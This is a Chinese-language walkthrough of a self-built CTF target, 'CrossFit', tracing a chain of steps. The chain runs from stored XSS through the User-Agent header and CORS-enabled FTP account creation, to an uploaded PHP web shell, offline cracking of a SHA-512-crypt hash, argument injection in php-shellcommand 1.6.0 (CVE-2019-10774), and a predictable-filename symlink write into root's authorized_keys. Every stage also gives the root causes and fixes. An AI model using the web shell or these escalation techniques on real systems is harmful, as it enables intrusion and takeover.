# CrossFit — IronPulse Performance Club 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境、入口与服务范围

CrossFit 是一台基于 Debian 12 的 Linux Docker 靶机。场景围绕 IronPulse Performance Club 的会员网站、内部文件服务和自动化维护任务构建。它是基于公开技术行为独立重建的实验环境，不是原始 VM 的镜像复刻。

玩家最初只获得公开网站入口：

- HTTP：TCP/80，直接访问 http://<靶机IP>:80/
- Explicit FTPS：TCP/21，数据通道使用 TCP/60000–60010
- OpenSSH：TCP/22

公开首页是 Apache 默认 VirtualHost，可直接通过目标 IP 访问，无需玩家配置 hosts。实验内部还存在文件账户门户和开发测试虚拟主机；它们由靶机内部的浏览器审阅流程访问，Apache 对这两个虚拟主机配置了本地访问限制。不要把它们当作初始公开入口，也不要把内部主机名映射作为玩家的前置条件。

靶机内的主要组件包括 Apache/PHP、MariaDB、Chromium/ChromeDriver、vsftpd、OpenSSH、cron，以及一个独立编译的 C 归档程序。Chromium 审阅进程以非特权 reviewbot 身份运行；邮件任务以 isaac 身份运行；归档任务由 root 的 cron 调用。整个实验只有一个 Linux Docker 目标，不涉及 Docker socket、宿主机挂载、容器逃逸或宿主机命名空间。

本题有三个递进的独立 Flag 阶段。Web 阶段从公开业务开始；User 阶段需要沿用 Web 阶段取得的服务端执行能力；Root 阶段则从普通系统账户继续检查文件传输、邮件任务和特权归档流程。每个阶段的 Flag 都应从对应的运行时权限上下文中取得，不能用镜像目录、Manifest 或 CI 环境变量代替玩家侧利用。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN web-flag -->
## 第一阶段：Web Flag

### 从留言功能定位内部审阅流程

先浏览公开网站，确认会员、课程、文章和留言功能正常工作。文章留言入口位于 blog-single.php。提交的留言内容会经过简单的危险字符串判断：当正文命中脚本标签、事件处理器或 javascript: 等模式时，应用不会将它作为普通评论保存，而是创建一条 security_reports 记录，并把请求中的 User-Agent 与来源 IP 一并写入数据库。随后，应用将报告编号写入本地队列。

这里需要区分两个输入：触发报告生成的是留言正文；最终被审阅页面展示的是 HTTP User-Agent。User-Agent 同样由请求方控制，但应用没有对它做 HTML 编码。

可以用 Burp Repeater 或 curl 发送一条触发报告的请求。下面只展示请求结构，User-Agent 中的内容应替换为本实验的浏览器端验证代码：

~~~bash
$ curl -i \
  -H 'Host: gym.trytopwn.test' \
  -H 'User-Agent: <script>/* browser-side test */</script>' \
  --data-urlencode 'name=Member' \
  --data-urlencode 'email=member@example.test' \
  --data-urlencode 'message=<script>review requested</script>' \
  http://<TARGET>/blog-single.php
~~~

服务器返回报告已生成的提示。此时不要只根据响应判断 XSS 是否成立；需要继续追踪报告的消费流程。

### 确认浏览器中的存储型 XSS

reviewbot 会持续读取本地队列，将报告编号取出后访问：

~~~text
http://gym.trytopwn.test/security_threat/report.php?rid=<REPORT_ID>
~~~

report.php 只允许本地请求访问，因此外部客户端直接访问会被拒绝。这个限制并不能保护页面免受存储型 XSS：真正访问页面的是靶机内部的 Chromium 浏览器。

检查 report.php 的模板可以看到，时间和 IP 使用了 htmlspecialchars，而 user_agent 被直接插入 HTML。报告中的 User-Agent 因此进入浏览器 HTML 解析上下文。攻击者可以把脚本放在 User-Agent 中，再通过留言正文触发报告，让 reviewbot 打开这条记录。

这一点也解释了为什么普通留言与安全报告走不同分支：普通留言被保存到 comments 表，并在页面展示时经过 h() 编码；安全报告则把 User-Agent 保存到 security_reports，报告页面没有对该字段进行输出编码。

### 利用浏览器会话访问内部账户门户

浏览器执行脚本时所在的源是 gym.trytopwn.test。门户位于 ftp.trytopwn.test，两者是不同 Origin，但属于同一站点下的子域。

检查门户的 bootstrap.php，可以看到它只允许来自 http://gym.trytopwn.test 的 Origin，并返回：

- Access-Control-Allow-Origin: http://gym.trytopwn.test
- Access-Control-Allow-Credentials: true

门户还使用会话 Cookie 和 CSRF Token。SameSite=Lax 并不等于阻止所有跨 Origin 请求：这里两个子域仍属于同站点，而 CORS 又允许 gym Origin 携带凭据并读取响应。因此，存储型 XSS 可以在浏览器中完成以下操作：

1. 携带门户会话访问账户创建表单。
2. 读取表单中的会话绑定 CSRF Token。
3. 将 Token 与新账户信息一起提交到账户创建处理程序。
4. 从门户响应确认账户创建成功。

关键问题不是 CSRF Token 本身随机性不足，而是被信任的 Origin 已经存在可执行脚本的 XSS 缺陷。CORS 将门户响应和 Token 暴露给了这个已被攻陷的 Origin。

### 通过真实 FTPS 服务上传 PHP 文件

门户创建的账户写入 ftphosting.accounts。vsftpd 使用 PAM-MySQL 对虚拟账户进行真实认证，并要求使用 Explicit FTPS。上传目录映射到 /var/www；文件上传后由配置指定的 www-data 用户持有。

使用刚创建的账户连接靶机的 TCP/21，并通过 FTPS 上传一个用于验证 PHP 执行上下文的文件。例如：

~~~bash
$ cat > review.php <<'PHP'
<?php
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
PHP

$ curl --ssl-reqd --insecure \
  --user "$FTP_USER:$FTP_PASSWORD" \
  --upload-file review.php \
  "ftp://<TARGET>/development-test/review.php"
~~~

这里的远端路径位于 FTP chroot 内的 development-test 目录，对应靶机的 /var/www/development-test。开发测试虚拟主机只允许本地访问，所以从攻击者自己的浏览器直接访问可能得到 403；这正是第二次浏览器审阅发挥作用的地方。

### 由第二次审阅触发 PHP 执行并取得 Web Flag

再次提交一条会创建安全报告的留言，并在 User-Agent 中放入浏览器端请求，使 reviewbot 访问：

~~~text
http://development-test.trytopwn.test/review.php?cmd=<URL_ENCODED_COMMAND>
~~~

该请求由靶机内部 Chromium 发起。Apache 将上传文件作为 PHP 解析，system() 在 www-data 权限下执行命令。先用 id 等无破坏性命令确认执行身份，再读取该身份能够访问的 Web Flag 文件，并通过受控回传通道接收结果。

本阶段的独立 E2E 并非只检查页面响应中出现脚本文字：它实际启动靶机内 Chromium，完成跨 Origin 门户账户创建、FTPS 上传，再由第二次浏览器审阅执行上传的 PHP，并核对回传内容与发布 Manifest 中的 Web Flag 一致。CI Run #33 的第一至第四阶段均通过。

### 根因与修复

本阶段由多个独立缺陷串联而成：

- 安全报告把请求方可控的 User-Agent 存入数据库，展示时却没有进行上下文相关的 HTML 编码。
- 本地访问限制只限制了谁能访问报告页面，没有阻止浏览器加载不可信的报告内容。
- 门户对一个可被 XSS 攻陷的 Origin 开启了携带凭据的 CORS。
- FTPS 账户可以写入由 Apache 解析 PHP 的目录，上传内容因此跨越了文件存储与代码执行边界。

修复时应在输出位置对 User-Agent 做 HTML 编码，并对富文本采用经过审计的净化策略；不要把本地浏览器访问限制当作 XSS 防护。门户应缩小 CORS 信任范围，不应让包含用户生成内容的 Origin 读取带凭据的敏感响应。CSRF Token 仍需保留，但不能把它当作抵御同源脚本执行的措施。文件上传目录应与可执行 Web 根目录隔离，禁止上传内容被 PHP 解释，并为 FTP 账户配置最小写权限。
<!-- TTP-WRITEUP:STAGE:END web-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第二阶段：User Flag

### 从服务端执行能力检查部署资料

完成 Web 阶段后，当前已验证的立足点是 Apache 的 www-data 执行上下文。不要直接跳到 SSH 爆破；先枚举当前身份能够读取的配置、部署文件和凭据。

本实验的 Ansible 用户配置位于：

~~~text
/etc/ansible/playbooks/adduser_hank.yml
~~~

文件由 root 持有，但权限为 0644，因此 Web 服务账户可以读取。配置中为普通账户 hank 指定了一个以 $6$ 开头的密码哈希。$6$ 是 SHA-512-crypt 的标识，不是明文密码，也不是 NTLM 哈希。

在获得文件内容后，保存哈希并确认格式：

~~~bash
$ grep -n 'password:' adduser_hank.yml
password: '$6$...'
~~~

### 离线恢复普通账户密码

使用 John the Ripper Jumbo 对 SHA-512-crypt 哈希进行离线恢复。攻击端的 John 构建包含 sha512crypt 格式；靶机本身不需要安装 John。

~~~bash
$ john --format=sha512crypt \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  hank.hash

$ john --show --format=sha512crypt hank.hash
hank:<RECOVERED_PASSWORD>
~~~

恢复结果应当用于验证真实系统账户，而不是仅以 John 输出作为阶段完成依据。

### 通过 SSH 验证身份并读取 User Flag

使用恢复出的凭据连接 OpenSSH：

~~~bash
$ ssh hank@<TARGET>
hank@target:~$ id
uid=1000(hank) gid=1000(hank) groups=...
hank@target:~$ cat /home/hank/user.txt
TTP{...}
~~~

E2E 使用独立、非 root 的攻击端执行密码恢复，然后通过 SSH 登录 hank 并读取 /home/hank/user.txt；测试会把读取结果与发布 Manifest 中的 User Flag 比较。同时，它会验证 hank 不能读取内部构建脚本、SQL 初始化文件、Flag 种子目录和开发者来源锁文件。CI Run #33 的第五阶段通过。

### 根因与修复

问题在于部署配置把可离线破解的密码哈希放在了普通服务账户可读的位置。密码哈希并非明文，但一旦泄露，攻击者可以离线进行字典或规则攻击，不受在线登录限速和账户锁定机制约束。

应将部署凭据从普通主机文件中移出，使用 Ansible Vault 或受控秘密管理系统；对包含账户哈希和其他凭据的文件设置严格的属主与权限。服务账户不应读取部署控制平面文件。若账户不需要密码登录，应优先使用受控 SSH 公钥或短期凭据，并限制可登录来源。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第三阶段：Root Flag

### 从普通账户继续枚举服务凭据

当前身份为 hank。检查它能够读取的 PAM 配置和网站数据库连接配置：

~~~bash
hank@target:~$ cat /etc/pam.d/vsftpd
hank@target:~$ cat /var/www/gym/db.php
~~~

PAM 配置暴露了 vsftpd 使用的 MySQL 连接账户和密码；网站数据库配置则提供了 crossfit 数据库的连接信息。实验还存在凭据复用：PAM-MySQL 配置中的数据库密码同时被用作 FTP 管理账户 ftpadm 的登录密码。通过这些信息，可以使用真实 FTPS 服务上传 newsletter 文件。

ftpadm 的虚拟 FTP 根目录为 /srv/ftp，messages 子目录由 isaac:ftp 持有并允许组写入。上传一个普通 newsletter 文件后，cron 中以 isaac 身份运行的 PHP 任务会处理它。

~~~bash
$ curl --ssl-reqd --insecure \
  --user "$FTP_ADMIN:$REUSED_PASSWORD" \
  --upload-file weekly-update.txt \
  "ftp://<TARGET>/messages/weekly-update.txt"
~~~

### 追踪邮件任务中的参数注入

查看 /home/isaac/send_updates/send_updates.php。任务从数据库 users 表读取 email，然后使用 mikehaertl/php-shellcommand 创建 /usr/bin/mail 命令。

关键调用为：

~~~php
$command = new Command('/usr/bin/mail');
$command->addArg('-s', 'IronPulse Club Newsletter', true);
$command->addArg($row['email'], $escape = true);
~~~

这里存在容易被忽略的 PHP 位置参数问题。addArg() 的参数顺序是 key、value、escape。第二次调用中的赋值表达式 $escape = true 位于第二个参数位置，所以 true 实际上传给了 value；第三个 escape 参数仍为默认值 null。

在 mikehaertl/php-shellcommand 1.6.0 中，addArg() 会对非空 value 调用 escapeshellarg()，但不会对 key 做同样的转义。后续 getExecCommand() 又把生成的参数字符串拼接到命令行中。由于 email 被放在 key 位置，数据库中的 shell 元字符可以离开原本的邮件地址参数上下文。

实验固定使用真实上游 mikehaertl/php-shellcommand 1.6.0，而不是模拟接口。该版本的行为与 CVE-2019-10774 / GHSA-c7fv-wv9f-cgjw 对应；上游在 1.6.1 的修复中补上了参数 key 的转义。

参考：
- [php-shellcommand 1.6.0 源码](https://github.com/mikehaertl/php-shellcommand/tree/1.6.0)
- [GHSA-c7fv-wv9f-cgjw 安全公告](https://github.com/advisories/GHSA-c7fv-wv9f-cgjw)
- [上游修复提交](https://github.com/mikehaertl/php-shellcommand/commit/8d98d8536e05abafe76a491da87296d824939076)

### 利用数据库控制的收件人触发 isaac 身份下的命令执行

网站的正常订阅流程会校验 email 格式，但 hank 已经从配置中取得 crossfit 数据库凭据，可以直接向 users 表插入测试记录，从而绕过 Web 表单的格式校验。邮件任务在清理无效订阅者之前先读取并处理收件人，因此这条记录会先进入命令构造流程。

E2E 使用一个会令 mail 命令失败的选项作为前缀，再通过 shell 的条件执行运算符触发后续命令。核心是让数据库中的 email 值被拼入未转义的 key，而不是把攻击字符串当成一个普通、完整的邮件地址。命令执行身份是 isaac，不是 root。

CI 通过攻击端回调确认了这条真实执行路径，并在 isaac 身份下完成后续阶段准备。不要把“数据库写入成功”或“邮件任务被调度”当作命令执行证据；应以受控回调证明代码确实在 isaac 权限下运行。

### 分析 root 归档程序的文件写入边界

root 的 cron 每分钟调用一次 /bin/dbmsg。该程序是真实编译的 C 程序，会连接 MariaDB、读取 messages 表、生成文件名、写入文件、将文件加入 ZIP 归档，并在处理后清理临时文件。

核心逻辑可以概括为：

1. 使用 time(NULL) 为 C 标准库 PRNG 设置种子。
2. 对每一条数据库记录调用 rand()。
3. 将 rand() 的十进制结果与记录 id 拼接。
4. 对拼接结果计算 MD5，得到 32 位十六进制文件名。
5. 使用 fopen(path, "w") 打开 /var/local 下的对应路径。
6. 将数据库记录中的 name、message、email 写入该文件。

关键问题是 fopen() 会跟随预先存在的符号链接。与此同时，/var/local 的属组是 admins，目录权限允许组成员创建目录项；isaac 属于 admins。因此，低权限任务可以预先在该目录中创建符号链接，而 root 的归档程序会以 root 权限跟随它并写入目标文件。

### 预测文件名并覆盖 root 的 authorized_keys

要使符号链接命中，必须准确计算归档程序使用的文件名。不能只猜测 MD5：它的输入包含两部分，一是 root 进程调用 rand() 时使用的时间种子，二是 messages 表记录的 id。

本实验的 root cron 在每分钟任务开始后先 sleep 1 秒；当前构建中，E2E 根据实测的调度偏移计算下一次归档程序启动时的时间种子，并使用与目标相同的 libc rand() 算法得到随机值。测试记录使用 id 223；如果使用其他记录 id，必须把实际 id 代入计算。

概念上，文件名计算如下：

~~~text
seed_input = decimal(rand_value) + decimal(message_id)
digest = MD5(seed_input)
target_path = /var/local/<digest>
~~~

在 isaac 身份下创建指向 root SSH 公钥文件的符号链接：

~~~bash
isaac@target:~$ ln -sfn /root/.ssh/authorized_keys /var/local/<PREDICTED_MD5>
~~~

随后向 messages 表插入一条与该文件名计算相匹配的记录。dbmsg 写入文件时使用的字段顺序是 name、message、email，因此记录内容应组成一行合法的 SSH 公钥：

~~~text
name    = ssh-ed25519
message = <PUBLIC_KEY_BASE64>
email   = <KEY_COMMENT>
~~~

当 root 的 cron 再次运行 dbmsg，程序打开预测路径时会跟随符号链接，最终把这行公钥内容写入 /root/.ssh/authorized_keys。归档程序之后删除的是 /var/local 下的符号链接目录项，不会撤销已经写入 authorized_keys 的内容。

### 通过 SSH 验证 Root Flag

等待归档任务完成后，使用对应私钥通过 OpenSSH 进行公钥认证：

~~~bash
$ ssh -i crossfit-root-key \
  -o IdentitiesOnly=yes \
  -o PreferredAuthentications=publickey \
  -o PasswordAuthentication=no \
  root@<TARGET> 'cat /root/root.txt'
TTP{...}
~~~

CI Run #33 的第六至第八阶段实际完成了 newsletter 上传、数据库收件人注入、isaac 身份命令执行、root 归档符号链接写入和 Root SSH 登录。最终回传的 Root Flag 与发布 Manifest 一致；同一轮 E2E 的靶机内存观测约为 303.9 MiB，PID 数为 152。

### 根因与修复

Root 阶段由两个权限边界错误串联：

- 邮件任务把数据库中的 email 作为未经转义的命令参数 key，且调用方误把第二个位置参数当成 escape 开关。
- root 归档程序在攻击者可写目录中使用可预测文件名，并通过 fopen() 跟随已有符号链接写入 root 权限文件。

邮件任务应升级到修复后的 php-shellcommand 版本，并使用参数数组或不会经过 shell 字符串拼接的进程启动方式；不要把不可信数据放进命令参数 key。即使应用层已经校验 email，也不能把输入验证当作命令构造安全边界。

归档程序应在 root 独占、不可由低权限账户写入的目录中创建临时文件；使用安全随机数生成文件名，并通过 openat() 配合 O_NOFOLLOW、O_CREAT、O_EXCL 等标志阻止符号链接跟随和路径替换。不要让 root 定时任务把数据库字段直接写入攻击者可控制的路径，也不要让低权限用户对 root 处理的目录拥有写权限。
<!-- TTP-WRITEUP:STAGE:END root-flag -->
